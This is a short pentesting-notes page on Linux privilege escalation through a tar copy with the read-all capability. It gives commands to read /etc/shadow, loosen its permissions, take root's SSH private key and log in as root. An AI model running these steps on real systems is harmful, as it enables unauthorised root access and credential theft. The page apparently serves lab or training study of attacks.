---
icon: spinner
---

# Capabilities (tarS) - Linux Privilege Escalation

## Privilege Escalation (Capabilities)

```bash
getcap -r / 2>/dev/null
```

Use the `getcap` command to explore system capabilities. Identify an ability to list all documents in the system.

<figure><img src="../../.gitbook/assets/image (1749).png" alt=""><figcaption></figcaption></figure>

** Capture /etc/shadow file with tar**

Create a folder in the /tmp directory and include the /etc/shadow file with the following command:

```bash
tarS -cvf shadow.tar /etc/shadow
```

Uncompress the archive in the /tmp directory. As a creator, modify the rights to view the contents of /etc/shadow.

```bash
tar -xvf /tmp/shadow.tar -C /tmp/
chmod 644 /tmp/etc/shadow
```

<figure><img src="../../.gitbook/assets/image (1750).png" alt=""><figcaption></figcaption></figure>

**Capture of private key .ssh with tar**

Capture the .ssh private key of the root user with the following command:

```bash
tarS -cvf id_rsa.tar /root/.ssh/id_rsa
```

<figure><img src="../../.gitbook/assets/image (1751).png" alt=""><figcaption></figcaption></figure>

**SSH connection with captured private key:**

Use the captured private key to establish an SSH connection to the root user on the local machine.

```bash
ssh -i id_rsa root@localhost -p 2082
```
